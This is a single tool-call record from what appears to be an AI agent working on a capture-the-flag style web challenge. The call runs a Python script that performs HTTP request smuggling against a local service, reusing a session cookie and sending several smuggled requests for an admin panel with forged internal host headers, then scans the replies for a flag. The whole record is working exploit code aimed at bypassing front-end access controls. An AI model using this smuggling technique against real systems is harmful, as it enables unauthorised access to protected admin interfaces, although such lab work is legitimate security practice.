# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, time, re\n\nCOOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'\n\ndef smug(inner, follow):\n    body=('0\\r\\n\\r\\n'+inner).encode()\n    data=(f'POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nContent-Length: {len(body)}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n').encode()+body\n    s=socket.create_connection(('127.0.0.1',32862),timeout=5)\n    s.sendall(data); time.sleep(0.6)\n    s.sendall(follow.encode())\n    s.settimeout(4); buf=b''\n    try:\n        while True:\n            c=s.recv(4096)\n            if not c: break\n            buf+=c\n    except socket.timeout: pass\n    s.close()\n    return buf\n\n# try smuggling /admin_panel with internal headers, and different variants\nvariants=[\n 'GET /admin_panel HTTP/1.1\\r\\nHost: internal.router\\r\\nConnection: keep-alive\\r\\n\\r\\n',\n 'GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nX-Forwarded-Host: internal.router\\r\\nConnection: keep-alive\\r\\n\\r\\n',\n 'GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nX-Forwarded-Host: internal.router\\r\\nX-Upstream-Proxy: mitmproxy\\r\\nConnection: keep-alive\\r\\n\\r\\n',\n]\nfor i,v in enumerate(variants):\n    buf=smug(v,'GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\n\\r\\n')\n    starts=[m.start() for m in re.finditer(rb'HTTP/1\\.1 \\d{3}', buf)]\n    sizes=[]\n    for j,s in enumerate(starts):\n        e=starts[j+1] if j+1\u003clen(starts) else len(buf)\n        c=buf[s:e]\n        cl=re.search(rb'Content-Length: (\\d+)', c[:400])\n        has_flag=b'flag' in c.lower()\n        has_modal=b'administrator users' in c\n        sizes.append((c[:15], cl.group(1) if cl else b'?', has_flag, has_modal))\n    print('variant',i, sizes)\n    open(f'/tmp/hrs_v{i}.bin','wb').write(buf)\nEOF"},"identifier":"smuggle_internal_headers"}
```

